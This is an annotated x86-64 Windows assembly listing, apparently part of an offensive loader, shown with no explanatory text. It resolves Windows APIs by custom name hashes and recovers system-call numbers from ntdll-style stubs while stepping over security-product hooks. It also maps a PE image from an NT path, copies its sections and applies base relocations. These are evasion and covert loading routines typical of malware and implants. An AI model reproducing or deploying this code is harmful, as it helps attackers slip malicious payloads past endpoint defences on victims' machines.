    nop
.L14d8:
    nop
.L14d9:
    nop
.L14da:
    nop
.L14db:
    nop
.L14dc:
    nop
.L14dd:
    nop
.L14de:
    nop
.L14df:
    nop
.L14e0:
    mov rax, qword ptr gs:[0x100]
.L14e9:
    test rax, rax
.L14ec:
    setne al
.L14ef:
    movzx eax, al
.L14f2:
    ret
.L14f3:
    nop
.L14f4:
    nop
.L14f5:
    nop
.L14f6:
    nop
.L14f7:
    nop
.L14f8:
    nop
.L14f9:
    nop
.L14fa:
    nop
.L14fb:
    nop
.L14fc:
    nop
.L14fd:
    nop
.L14fe:
    nop
.L14ff:
    nop
.L1500:
    test rdx, rdx
.L1503:
    je short .L1510
.L1505:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x1520 */
.L150a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1510:
    xor eax, eax
.L1512:
    ret
.L1513:
    nop
.L1514:
    nop
.L1515:
    nop
.L1516:
    nop
.L1517:
    nop
.L1518:
    nop
.L1519:
    nop
.L151a:
    nop
.L151b:
    nop
.L151c:
    nop
.L151d:
    nop
.L151e:
    nop
.L151f:
    nop
.L1520:
    push r12
.L1522:
    mov r12, rdx
.L1525:
    push rbx
.L1526:
    sub rsp, 0x38
.L152a:
    mov rax, qword ptr [rcx + 0xe8]
.L1531:
    test rax, rax
.L1534:
    je short .L1570
.L1536:
    mov rcx, r12
.L1539:
    lea rdx, [rsp + 0x28]
.L153e:
    xor r8d, r8d
.L1541:
    mov qword ptr [rsp + 0x28], 0
.L154a:
    call rax
.L154c:
    mov rcx, rax
.L154f:
    xor eax, eax
.L1551:
    test rcx, rcx
.L1554:
    je short .L1560
.L1556:
    mov rdx, qword ptr [rsp + 0x28]
.L155b:
    call .L1320
.L1560:
    add rsp, 0x38
.L1564:
    pop rbx
.L1565:
    pop r12
.L1567:
    ret
.L1568:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1570:
    mov r8, qword ptr [rcx]
.L1573:
    mov edx, 0x5775ba57   /* API hash 0x5775ba57 -> RtlLookupFunctionEntry */
.L1578:
    mov rbx, rcx
.L157b:
    call .Lfc0
.L1580:
    mov qword ptr [rbx + 0xe8], rax
.L1587:
    jmp short .L1536
.L1589:
    nop
.L158a:
    nop
.L158b:
    nop
.L158c:
    nop
.L158d:
    nop
.L158e:
    nop
.L158f:
    nop
.L1590:
    test rcx, rcx
.L1593:
    je .L1780
.L1599:
    test rdx, rdx
.L159c:
    je .L1780
.L15a2:
    push rbp
.L15a3:
    xor r9d, r9d
.L15a6:
    mov rbp, rsp
.L15a9:
    push rdi
.L15aa:
    push rsi
.L15ab:
    push rbx
.L15ac:
    and rsp, 0xfffffffffffffff0
.L15b0:
    sub rsp, 0xe0
.L15b7:
    movzx eax, byte ptr [rcx]
.L15ba:
    test al, al
.L15bc:
    je .L1790
.L15c2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L15c8:
    add r9, 1
.L15cc:
    cmp byte ptr [rcx + r9], 0
.L15d1:
    jne short .L15c8
.L15d3:
    movzx r8d, byte ptr [rdx]
.L15d7:
    movsxd rsi, r9d
.L15da:
    test r8b, r8b
.L15dd:
    je .L17b0
.L15e3:
    xor r9d, r9d
.L15e6:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L15f0:
    add r9, 1
.L15f4:
    cmp byte ptr [rdx + r9], 0
.L15f9:
    jne short .L15f0
.L15fb:
    mov r10d, r9d
.L15fe:
    mov r11, rsp
.L1601:
    test esi, esi
.L1603:
    jle short .L162f
.L1605:
    xor r9d, r9d
.L1608:
    mov r11, rsp
.L160b:
    jmp short .L1615
.L160d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L1610:
    movzx eax, byte ptr [rcx + r9]
.L1615:
    lea edi, [rax - 0x41]
.L1618:
    lea ebx, [rax + 0x20]
.L161b:
    cmp dil, 0x1a
.L161f:
    cmovb eax, ebx
.L1622:
    mov byte ptr [r11 + r9], al
.L1626:
    add r9, 1
.L162a:
    cmp esi, r9d
.L162d:
    jg short .L1610
.L162f:
    test r10d, r10d
.L1632:
    jle .L17c0
.L1638:
    lea edi, [r10 - 1]
.L163c:
    xor eax, eax
.L163e:
    lea rbx, [rsp + 0x70]
.L1643:
    jmp short .L1651
.L1645:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L1648:
    movzx r8d, byte ptr [rdx + rax + 1]
.L164e:
    mov rax, rcx
.L1651:
    lea r9d, [r8 - 0x41]
.L1655:
    lea ecx, [r8 + 0x20]
.L1659:
    cmp r9b, 0x1a
.L165d:
    cmovb r8d, ecx
.L1661:
    lea rcx, [rax + 1]
.L1665:
    mov byte ptr [rbx + rax], r8b
.L1669:
    cmp rdi, rax
.L166c:
    jne short .L1648
.L166e:
    movsxd r9, r10d
.L1671:
    mov byte ptr [rsp + rsi], 0
.L1675:
    mov rcx, rbx
.L1678:
    mov rdx, r11
.L167b:
    mov byte ptr [rsp + r9 + 0x70], 0
.L1681:
    jmp short .L1691
.L1683:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1688:
    cmp al, r8b
.L168b:
    jne .L1760
.L1691:
    movzx eax, byte ptr [rdx]
.L1694:
    add rdx, 1
.L1698:
    add rcx, 1
.L169c:
    movzx r8d, byte ptr [rcx - 1]
.L16a1:
    test al, al
.L16a3:
    jne short .L1688
.L16a5:
    movzx eax, r8b
.L16a9:
    neg eax
.L16ab:
    mov r9d, 1
.L16b1:
    test eax, eax
.L16b3:
    je short .L1712
.L16b5:
    movzx r8d, byte ptr [rsp + 0x70]
.L16bb:
    test r8b, r8b
.L16be:
    je short .L1712
.L16c0:
    movzx r10d, byte ptr [rsp]
.L16c5:
    test r10b, r10b
.L16c8:
    je short .L1712
.L16ca:
    mov eax, r10d
.L16cd:
    mov r9, r11
.L16d0:
    jmp short .L16e5
.L16d2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L16d8:
    movzx eax, byte ptr [r9 + 1]
.L16dd:
    add r9, 1
.L16e1:
    test al, al
.L16e3:
    je short .L172e
.L16e5:
    cmp r8b, al
.L16e8:
    jne short .L16d8
.L16ea:
    mov rax, r9
.L16ed:
    mov ecx, r8d
.L16f0:
    mov rdx, rbx
.L16f3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L16f8:
    add rax, 1
.L16fc:
    add rdx, 1
.L1700:
    cmp byte ptr [rax - 1], cl
.L1703:
    jne short .L16d8
.L1705:
    movzx ecx, byte ptr [rdx]
.L1708:
    test cl, cl
.L170a:
    jne short .L16f8
.L170c:
    mov r9d, 1
.L1712:
    lea rsp, [rbp - 0x18]
.L1716:
    mov eax, r9d
.L1719:
    pop rbx
.L171a:
    pop rsi
.L171b:
    pop rdi
.L171c:
    pop rbp
.L171d:
    ret
.L171e:
    .byte 0x66,0x90   /* nop */
.L1720:
    movzx r8d, byte ptr [rbx + 1]
.L1725:
    add rbx, 1
.L1729:
    test r8b, r8b
.L172c:
    je short .L1768
.L172e:
    cmp r10b, r8b
.L1731:
    jne short .L1720
.L1733:
    mov rax, rbx
.L1736:
    mov ecx, r10d
.L1739:
    mov rdx, r11
.L173c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L1740:
    add rax, 1
.L1744:
    add rdx, 1
.L1748:
    cmp byte ptr [rax - 1], cl
.L174b:
    jne short .L1720
.L174d:
    movzx ecx, byte ptr [rdx]
.L1750:
    test cl, cl
.L1752:
    jne short .L1740
.L1754:
    jmp short .L170c
.L1756:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L1760:
    sub eax, r8d
.L1763:
    jmp .L16ab
.L1768:
    lea rsp, [rbp - 0x18]
.L176c:
    xor r9d, r9d
.L176f:
    pop rbx
.L1770:
    mov eax, r9d
.L1773:
    pop rsi
.L1774:
    pop rdi
.L1775:
    pop rbp
.L1776:
    ret
.L1777:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1780:
    xor r9d, r9d
.L1783:
    mov eax, r9d
.L1786:
    ret
.L1787:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1790:
    movzx r8d, byte ptr [rdx]
.L1794:
    xor esi, esi
.L1796:
    xor r10d, r10d
.L1799:
    mov r11, rsp
.L179c:
    lea rbx, [rsp + 0x70]
.L17a1:
    test r8b, r8b
.L17a4:
    jne .L15e3
.L17aa:
    jmp .L166e
.L17af:
    nop
.L17b0:
    xor r10d, r10d
.L17b3:
    test r9d, r9d
.L17b6:
    jg .L1605
.L17bc:
    mov r11, rsp
.L17bf:
    nop
.L17c0:
    lea rbx, [rsp + 0x70]
.L17c5:
    jmp .L166e
.L17ca:
    nop
.L17cb:
    nop
.L17cc:
    nop
.L17cd:
    nop
.L17ce:
    nop
.L17cf:
    nop
.L17d0:
    mov eax, dword ptr [rcx + 0xb4]
.L17d6:
    test eax, eax
.L17d8:
    je .L1860
.L17de:
    push rbx
.L17df:
    mov r8, qword ptr [rdx]
.L17e2:
    mov rbx, rdx
.L17e5:
    mov r11d, dword ptr [rcx + 0xb0]
.L17ec:
    add r11, r8
.L17ef:
    mov eax, dword ptr [r11 + 4]
.L17f3:
    test eax, eax
.L17f5:
    je short .L1858
.L17f7:
    mov rdx, r8
.L17fa:
    sub rdx, qword ptr [rcx + 0x30]
.L17fe:
    .byte 0x66,0x90   /* nop */
.L1800:
    mov r10d, eax
.L1803:
    mov r9d, dword ptr [r11]
.L1806:
    lea rax, [r11 + 8]
.L180a:
    lea rcx, [r10 - 8]
.L180e:
    add r9, r8
.L1811:
    mov r8, rcx
.L1814:
    and r8, 0xfffffffffffffffe
.L1818:
    add r8, rax
.L181b:
    shr rcx, 1
.L181e:
    je short .L1842
.L1820:
    movzx ecx, byte ptr [rax + 1]
.L1824:
    and ecx, 0xfffffff0
.L1827:
    cmp cl, 0xa0
.L182a:
    jne short .L1839
.L182c:
    movzx ecx, word ptr [rax]
.L182f:
    and ecx, 0xfff
.L1835:
    add qword ptr [rcx + r9], rdx
.L1839:
    add rax, 2
.L183d:
    cmp rax, r8
.L1840:
    jne short .L1820
.L1842:
    add r11, r10
.L1845:
    mov eax, dword ptr [r11 + 4]
.L1849:
    test eax, eax
.L184b:
    je short .L1858
.L184d:
    mov r8, qword ptr [rbx]
.L1850:
    jmp short .L1800
.L1852:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1858:
    pop rbx
.L1859:
    ret
.L185a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1860:
    ret
.L1861:
    nop
.L1862:
    nop
.L1863:
    nop
.L1864:
    nop
.L1865:
    nop
.L1866:
    nop
.L1867:
    nop
.L1868:
    nop
.L1869:
    nop
.L186a:
    nop
.L186b:
    nop
.L186c:
    nop
.L186d:
    nop
.L186e:
    nop
.L186f:
    nop
.L1870:
    cmp byte ptr [rcx - 1], 0xcc
.L1874:
    je short .L18be
.L1876:
    test r8d, r8d
.L1879:
    je short .L1898
.L187b:
    movzx r8d, byte ptr [rcx + 3]
.L1880:
    movzx r9d, byte ptr [rcx]
.L1884:
    cmp r8b, 0xe9
.L1888:
    je short .L1890
.L188a:
    cmp r9b, 0xe9
.L188e:
    jne short .L18c8
.L1890:
    add edx, 1
.L1893:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1898:
    mov rax, rcx
.L189b:
    movzx r8d, byte ptr [rcx - 0x1d]
.L18a0:
    sub rcx, 0x20
.L18a4:
    movzx r9d, byte ptr [rax - 0x20]
.L18a9:
    cmp r8b, 0xe9
.L18ad:
    je short .L18b5
.L18af:
    cmp r9b, 0xe9
.L18b3:
    jne short .L18c8
.L18b5:
    add edx, 1
.L18b8:
    cmp byte ptr [rax - 0x21], 0xcc
.L18bc:
    jne short .L1898
.L18be:
    xor eax, eax
.L18c0:
    ret
.L18c1:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L18c8:
    xor eax, eax
.L18ca:
    cmp r9b, 0x4c
.L18ce:
    je short .L18d8
.L18d0:
    ret
.L18d1:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L18d8:
    cmp byte ptr [rcx + 1], 0x8b
.L18dc:
    jne short .L18d0
.L18de:
    cmp byte ptr [rcx + 2], 0xd1
.L18e2:
    jne short .L18be
.L18e4:
    cmp r8b, 0xb8
.L18e8:
    jne short .L18be
.L18ea:
    cmp byte ptr [rcx + 6], 0
.L18ee:
    jne short .L18d0
.L18f0:
    movzx eax, byte ptr [rcx + 5]
.L18f4:
    shl eax, 8
.L18f7:
    mov r8d, eax
.L18fa:
    movzx eax, byte ptr [rcx + 4]
.L18fe:
    or eax, r8d
.L1901:
    add eax, edx
.L1903:
    ret
.L1904:
    nop
.L1905:
    nop
.L1906:
    nop
.L1907:
    nop
.L1908:
    nop
.L1909:
    nop
.L190a:
    nop
.L190b:
    nop
.L190c:
    nop
.L190d:
    nop
.L190e:
    nop
.L190f:
    nop
.L1910:
    movabs rax, 0x5c003f003f005c   /* UTF-16LE literal "\??\" */
.L191a:
    push rbp
.L191b:
    mov rbp, rsp
.L191e:
    push r15
.L1920:
    push r14
.L1922:
    push r13
.L1924:
    mov r13, r8
.L1927:
    push r12
.L1929:
    push rdi
.L192a:
    mov rdi, rdx
.L192d:
    push rsi
.L192e:
    mov rsi, rcx
.L1931:
    mov rcx, r8
.L1934:
    push rbx
.L1935:
    and rsp, 0xfffffffffffffff0
.L1939:
    sub rsp, 0x120
.L1940:
    mov qword ptr [rsp + 0xb6], rax
.L1948:
    xor eax, eax
.L194a:
    mov word ptr [rsp + 0xbe], ax
.L1952:
    call .L3080
.L1957:
    xor ecx, ecx
.L1959:
    lea edx, [rax + rax + 0xa]
.L195d:
    mov r12, rax
.L1960:
    call .L1d50
.L1965:
    mov r12d, r12d
.L1968:
    lea rdx, [rsp + 0xb6]
.L1970:
    mov r8d, 8
.L1976:
    mov rbx, rax
.L1979:
    mov rcx, rax
.L197c:
    call .L2f70
.L1981:
    lea r8, [r12 + r12]
.L1985:
    mov rdx, r13
.L1988:
    lea rcx, [rbx + 8]
.L198c:
    call .L2f70
.L1991:
    mov rcx, rbx
.L1994:
    mov qword ptr [rsp + 0xc8], rbx
.L199c:
    mov qword ptr [rsp + 0xc0], 0
.L19a8:
    call .L3080
.L19ad:
    mov dword ptr [rsp + 0x30], 0x60
.L19b5:
    mov rcx, rsi
.L19b8:
    lea rdx, [rsp + 0x80]
.L19c0:
    add eax, eax
.L19c2:
    mov dword ptr [rsp + 0x28], 1
.L19ca:
    lea r9, [rsp + 0xf0]
.L19d2:
    mov r8d, 0x120089
.L19d8:
    mov word ptr [rsp + 0xc0], ax
.L19e0:
    add eax, 2
.L19e3:
    mov word ptr [rsp + 0xc2], ax
.L19eb:
    lea rax, [rsp + 0xc0]
.L19f3:
    mov qword ptr [rsp + 0x100], rax
.L19fb:
    lea rax, [rsp + 0xd0]
.L1a03:
    mov qword ptr [rsp + 0x20], rax
.L1a08:
    mov qword ptr [rsp + 0xd0], 0
.L1a14:
    mov qword ptr [rsp + 0xd8], 0
.L1a20:
    mov dword ptr [rsp + 0xf0], 0x30
.L1a2b:
    mov qword ptr [rsp + 0xf8], 0
.L1a37:
    mov dword ptr [rsp + 0x108], 0x40
.L1a42:
    mov qword ptr [rsp + 0x110], 0
.L1a4e:
    mov qword ptr [rsp + 0x118], 0
.L1a5a:
    mov qword ptr [rsp + 0x80], 0
.L1a66:
    call .L38e0
.L1a6b:
    test eax, eax
.L1a6d:
    je short .L1a80
.L1a6f:
    lea rsp, [rbp - 0x38]
.L1a73:
    pop rbx
.L1a74:
    pop rsi
.L1a75:
    pop rdi
.L1a76:
    pop r12
.L1a78:
    pop r13
.L1a7a:
    pop r14
.L1a7c:
    pop r15
.L1a7e:
    pop rbp
.L1a7f:
    ret
.L1a80:
    movsxd r13, dword ptr [rdi + 0x3c]
.L1a84:
    xor ecx, ecx
.L1a86:
    mov qword ptr [rsp + 0xe0], 0
.L1a92:
    mov qword ptr [rsp + 0xe8], 0
.L1a9e:
    mov qword ptr [rsp + 0x88], 0
.L1aaa:
    add r13, rdi
.L1aad:
    mov r14d, dword ptr [r13 + 0x50]
.L1ab1:
    mov edx, r14d
.L1ab4:
    call .L1d50
.L1ab9:
    mov dword ptr [rsp + 0x38], r14d
.L1abe:
    xor r9d, r9d
.L1ac1:
    xor r8d, r8d
.L1ac4:
    mov r12, rax
.L1ac7:
    lea rax, [rsp + 0x88]
.L1acf:
    mov rcx, rsi
.L1ad2:
    mov qword ptr [rsp + 0x48], 0
.L1adb:
    mov qword ptr [rsp + 0x40], rax
.L1ae0:
    lea rax, [rsp + 0xe0]
.L1ae8:
    mov rdx, qword ptr [rsp + 0x80]
.L1af0:
    mov qword ptr [rsp + 0x30], r12
.L1af5:
    mov qword ptr [rsp + 0x28], rax
.L1afa:
    mov qword ptr [rsp + 0x20], 0
.L1b03:
    call .L3c20
.L1b08:
    test eax, eax
.L1b0a:
    jne .L1a6f
.L1b10:
    movzx eax, word ptr [r13 + 0x14]
.L1b15:
    movsxd r10, dword ptr [r12 + 0x3c]
.L1b1a:
    lea r14, [rsp + 0x90]
.L1b22:
    lea r9, [rsp + 0x98]
.L1b2a:
    mov r8, r14
.L1b2d:
    mov dword ptr [rsp + 0x7c], 0
.L1b35:
    lea rdx, [r13 + rax + 0x18]
.L1b3a:
    lea r15, [r10 + r12]
.L1b3e:
    mov qword ptr [rsp + 0x50], r9
.L1b43:
    mov eax, dword ptr [rdx + 0xc]
.L1b46:
    add rax, rdi
.L1b49:
    mov qword ptr [rsp + 0x90], rax
.L1b51:
    mov eax, dword ptr [rdx + 8]
.L1b54:
    mov rdx, 0xffffffffffffffff
.L1b5b:
    mov qword ptr [rsp + 0x98], rax
.L1b63:
    movzx eax, word ptr [r15 + 0x14]
.L1b68:
    lea rax, [r15 + rax + 0x18]
.L1b6d:
    mov ecx, dword ptr [rax + 0x14]
.L1b70:
    mov eax, dword ptr [rax + 0x10]
.L1b73:
    mov dword ptr [rsp + 0x20], 0x40
.L1b7b:
    mov dword ptr [rsp + 0x5c], eax
.L1b7f:
    lea rax, [rsp + 0x7c]
.L1b84:
    mov qword ptr [rsp + 0x28], rax
.L1b89:
    mov dword ptr [rsp + 0x60], ecx
.L1b8d:
    mov rcx, rsi
.L1b90:
    mov qword ptr [rsp + 0x68], rax
.L1b95:
    call .L39e0
.L1b9a:
    test eax, eax
.L1b9c:
    jne .L1a6f
.L1ba2:
    mov edx, dword ptr [rsp + 0x60]
.L1ba6:
    mov r8d, dword ptr [rsp + 0x5c]
.L1bab:
    mov rcx, qword ptr [rsp + 0x90]
.L1bb3:
    add rdx, r12
.L1bb6:
    call .L2f70
.L1bbb:
    mov rax, qword ptr [rsp + 0x68]
.L1bc0:
    mov r8, r14
.L1bc3:
    mov rcx, rsi
.L1bc6:
    mov r9, qword ptr [rsp + 0x50]
.L1bcb:
    mov rdx, 0xffffffffffffffff
.L1bd2:
    mov qword ptr [rsp + 0x28], rax
.L1bd7:
    mov eax, dword ptr [rsp + 0x7c]
.L1bdb:
    mov dword ptr [rsp + 0x20], eax
.L1bdf:
    call .L39e0
.L1be4:
    test eax, eax
.L1be6:
    jne .L1a6f
.L1bec:
    mov eax, dword ptr [r13 + 0x88]
.L1bf3:
    mov ecx, dword ptr [r15 + 0x88]
.L1bfa:
    mov rdx, r12
.L1bfd:
    lea r10, [rax + rdi]
.L1c01:
    mov edi, dword ptr [r13 + 0x8c]
.L1c08:
    lea r13, [rsp + 0xa0]
.L1c10:
    mov qword ptr [rsp + 0xa0], r10
.L1c18:
    mov qword ptr [rsp + 0x60], r10
.L1c1d:
    mov qword ptr [rsp + 0xa8], rdi
.L1c25:
    call .L380
.L1c2a:
    mov r15, qword ptr [rsp + 0x68]
.L1c2f:
    mov r8, r13
.L1c32:
    mov rcx, rsi
.L1c35:
    mov dword ptr [rsp + 0x20], 4
.L1c3d:
    lea r9, [rsp + 0xa8]
.L1c45:
    mov r14d, eax
.L1c48:
    mov rdx, 0xffffffffffffffff
.L1c4f:
    mov qword ptr [rsp + 0x28], r15
.L1c54:
    mov dword ptr [rsp + 0x7c], 0
.L1c5c:
    mov qword ptr [rsp + 0x68], r9
.L1c61:
    call .L39e0
.L1c66:
    test eax, eax
.L1c68:
    jne .L1a6f
.L1c6e:
    mov r10, qword ptr [rsp + 0x60]
.L1c73:
    mov edx, r14d
.L1c76:
    mov r8, rdi
.L1c79:
    add rdx, r12
.L1c7c:
    mov rcx, r10
.L1c7f:
    call .L2f70
.L1c84:
    mov eax, dword ptr [rsp + 0x7c]
.L1c88:
    mov r8, r13
.L1c8b:
    mov rcx, rsi
.L1c8e:
    mov qword ptr [rsp + 0x28], r15
.L1c93:
    mov r9, qword ptr [rsp + 0x68]
.L1c98:
    mov rdx, 0xffffffffffffffff
.L1c9f:
    mov dword ptr [rsp + 0x20], eax
.L1ca3:
    call .L39e0
.L1ca8:
    test eax, eax
.L1caa:
    jne .L1a6f
.L1cb0:
    mov rax, qword ptr gs:[0x30]
.L1cb9:
    mov rax, qword ptr [rax + 0x60]
.L1cbd:
    mov r8, r12
.L1cc0:
    xor edx, edx
.L1cc2:
    mov rcx, qword ptr [rax + 0x30]
.L1cc6:
    call qword ptr [rsi + 0xc8]
.L1ccc:
    mov r8, rbx
.L1ccf:
    xor edx, edx
.L1cd1:
    mov rax, qword ptr gs:[0x30]
.L1cda:
    mov rax, qword ptr [rax + 0x60]
.L1cde:
    mov rcx, qword ptr [rax + 0x30]
.L1ce2:
    call qword ptr [rsi + 0xc8]
.L1ce8:
    jmp .L1a6f
.L1ced:
    nop
.L1cee:
    nop
.L1cef:
    nop
/* custom 32-bit API-name hash (case-sensitive export name) */
.L1cf0:
    movzx eax, byte ptr [rcx]
.L1cf3:
    test al, al
.L1cf5:
    je short .L1d40
.L1cf7:
    mov r8d, 0x10
.L1cfd:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L1d00:
    movsx edx, al
.L1d03:
    add rcx, 1
.L1d07:
    lea eax, [rdx + r8]
.L1d0b:
    mov edx, eax
.L1d0d:
    shr edx, 8
.L1d10:
    add eax, edx
.L1d12:
    mov r8d, eax
.L1d15:
    shl r8d, 7
.L1d19:
    xor r8d, eax
.L1d1c:
    movzx eax, byte ptr [rcx]
.L1d1f:
    test al, al
.L1d21:
    jne short .L1d00
.L1d23:
    mov eax, r8d
.L1d26:
    xor eax, 9
.L1d29:
    add r8d, eax
.L1d2c:
    mov eax, r8d
.L1d2f:
    shl eax, 0xd
.L1d32:
    xor eax, r8d
.L1d35:
    mov r8d, eax
.L1d38:
    shr r8d, 0x13
.L1d3c:
    add eax, r8d
.L1d3f:
    ret
.L1d40:
    mov eax, 0x52029
.L1d45:
    ret
.L1d46:
    nop
.L1d47:
    nop
.L1d48:
    nop
.L1d49:
    nop
.L1d4a:
    nop
.L1d4b:
    nop
.L1d4c:
    nop
.L1d4d:
    nop
.L1d4e:
    nop
.L1d4f:
    nop
.L1d50:
    push rsi
.L1d51:
    push rbx
.L1d52:
    mov ebx, edx
.L1d54:
    sub rsp, 0x28
.L1d58:
    test ebx, ebx
.L1d5a:
    je short .L1dc0
.L1d5c:
    mov rsi, rcx
.L1d5f:
    call .L12e0
.L1d64:
    xor ecx, ecx
.L1d66:
    mov edx, 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L1d6b:
    mov r8, rax
.L1d6e:
    call .Lfc0
.L1d73:
    lea r8d, [rbx + 1]
.L1d77:
    mov rdx, qword ptr gs:[0x30]
.L1d80:
    mov rdx, qword ptr [rdx + 0x60]
.L1d84:
    mov rcx, qword ptr [rdx + 0x30]
.L1d88:
    mov edx, 8
.L1d8d:
    call rax
.L1d8f:
    test rsi, rsi
.L1d92:
    je short .L1db0
.L1d94:
    test rax, rax
.L1d97:
    je short .L1dc0
.L1d99:
    xor edx, edx
.L1d9b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1da0:
    movzx ecx, byte ptr [rsi + rdx]
.L1da4:
    mov byte ptr [rax + rdx], cl
.L1da7:
    add rdx, 1
.L1dab:
    cmp rbx, rdx
.L1dae:
    jne short .L1da0
.L1db0:
    add rsp, 0x28
.L1db4:
    pop rbx
.L1db5:
    pop rsi
.L1db6:
    ret
.L1db7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1dc0:
    add rsp, 0x28
.L1dc4:
    xor eax, eax
.L1dc6:
    pop rbx
.L1dc7:
    pop rsi
.L1dc8:
    ret
.L1dc9:
    nop
.L1dca:
    nop
.L1dcb:
    nop
.L1dcc:
    nop
.L1dcd:
    nop
.L1dce:
    nop
.L1dcf:
    nop
.L1dd0:
    sub rsp, 0x28
.L1dd4:
    test rcx, rcx
.L1dd7:
    je short .L1e40
.L1dd9:
    call .L30a0
.L1dde:
    add eax, eax
.L1de0:
    sub eax, 1
.L1de3:
    mov r8d, 0x10
.L1de9:
    lea r9, [rcx + rax + 1]
.L1dee:
    .byte 0x66,0x90   /* nop */
.L1df0:
    movzx eax, byte ptr [rcx]
.L1df3:
    cmp al, 0x60
.L1df5:
    lea edx, [rax - 0x20]
.L1df8:
    cmova eax, edx
.L1dfb:
    add rcx, 1
.L1dff:
    movzx edx, al
.L1e02:
    lea eax, [rdx + r8]
.L1e06:
    mov edx, eax
.L1e08:
    shr edx, 8
.L1e0b:
    add eax, edx
.L1e0d:
    mov r8d, eax
.L1e10:
    shl r8d, 7
.L1e14:
    xor r8d, eax
.L1e17:
    cmp rcx, r9
.L1e1a:
    jne short .L1df0
.L1e1c:
    mov eax, r8d
.L1e1f:
    add rsp, 0x28
.L1e23:
    xor eax, 9
.L1e26:
    add eax, r8d
.L1e29:
    mov r8d, eax
.L1e2c:
    shl r8d, 0xd
.L1e30:
    xor eax, r8d
.L1e33:
    mov r8d, eax
.L1e36:
    shr r8d, 0x13
.L1e3a:
    add eax, r8d
.L1e3d:
    ret
.L1e3e:
    .byte 0x66,0x90   /* nop */
.L1e40:
    xor eax, eax
.L1e42:
    jmp short .L1de0
.L1e44:
    nop
.L1e45:
    nop
.L1e46:
    nop
.L1e47:
    nop
.L1e48:
    nop
.L1e49:
    nop
.L1e4a:
    nop
.L1e4b:
    nop
.L1e4c:
    nop
.L1e4d:
    nop
.L1e4e:
    nop
.L1e4f:
    nop
.L1e50:
    push r13
.L1e52:
    mov eax, 0x2b
.L1e57:
    mov r13, rcx
.L1e5a:
    push r12
.L1e5c:
    mov r12, rdx
.L1e5f:
    push rsi
.L1e60:
    mov rcx, r12
.L1e63:
    push rbx
.L1e64:
    sub rsp, 0x38
.L1e68:
    lea rdx, [rsp + 0x2e]
.L1e6d:
    mov word ptr [rsp + 0x2e], ax
.L1e72:
    call .L3020
.L1e77:
    mov rbx, rax
.L1e7a:
    lea rcx, [rax + 3]
.L1e7e:
    call .L2f20
.L1e83:
    sub ebx, r12d
.L1e86:
    mov byte ptr [r12 + rbx], 0
.L1e8b:
    test r12, r12
.L1e8e:
    je short .L1ea3
.L1e90:
    mov rdx, r12
.L1e93:
    mov rcx, r13
.L1e96:
    mov rsi, rax
.L1e99:
    call .Lcf0
.L1e9e:
    test rax, rax
.L1ea1:
    jne short .L1eb0
.L1ea3:
    add rsp, 0x38
.L1ea7:
    xor eax, eax
.L1ea9:
    pop rbx
.L1eaa:
    pop rsi
.L1eab:
    pop r12
.L1ead:
    pop r13
.L1eaf:
    ret
.L1eb0:
    add rsp, 0x38
.L1eb4:
    mov esi, esi
.L1eb6:
    pop rbx
.L1eb7:
    add rax, rsi
.L1eba:
    pop rsi
.L1ebb:
    pop r12
.L1ebd:
    pop r13
.L1ebf:
    ret
.L1ec0:
    push rbp
.L1ec1:
    mov rbp, rsp
.L1ec4:
    push r15
.L1ec6:
    mov r15, rcx
.L1ec9:
    push r14
.L1ecb:
    push r13
.L1ecd:
    push r12
.L1ecf:
    push rdi
.L1ed0:
    push rsi
.L1ed1:
    push rbx
.L1ed2:
    and rsp, 0xfffffffffffffff0
.L1ed6:
    sub rsp, 0xf0
.L1edd:
    mov rcx, qword ptr [rdx + 8]
.L1ee1:
    mov qword ptr [rbp + 0x18], rdx
.L1ee5:
    mov qword ptr [rbp + 0x20], r8
.L1ee9:
    cmp ecx, 0xb
.L1eec:
    jg short .L1f21
.L1eee:
    mov edx, 0xb
.L1ef3:
    movsxd r8, ecx
.L1ef6:
    mov rax, qword ptr [rbp + 0x18]
.L1efa:
    mov rsi, qword ptr [rbp + 0x18]
.L1efe:
    sub edx, ecx
.L1f00:
    add rdx, r8
.L1f03:
    lea rax, [rax + r8*8]
.L1f07:
    lea rdx, [rsi + rdx*8 + 8]
.L1f0c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L1f10:
    mov qword ptr [rax + 0x10], 0
.L1f18:
    add rax, 8
.L1f1c:
    cmp rdx, rax
.L1f1f:
    jne short .L1f10
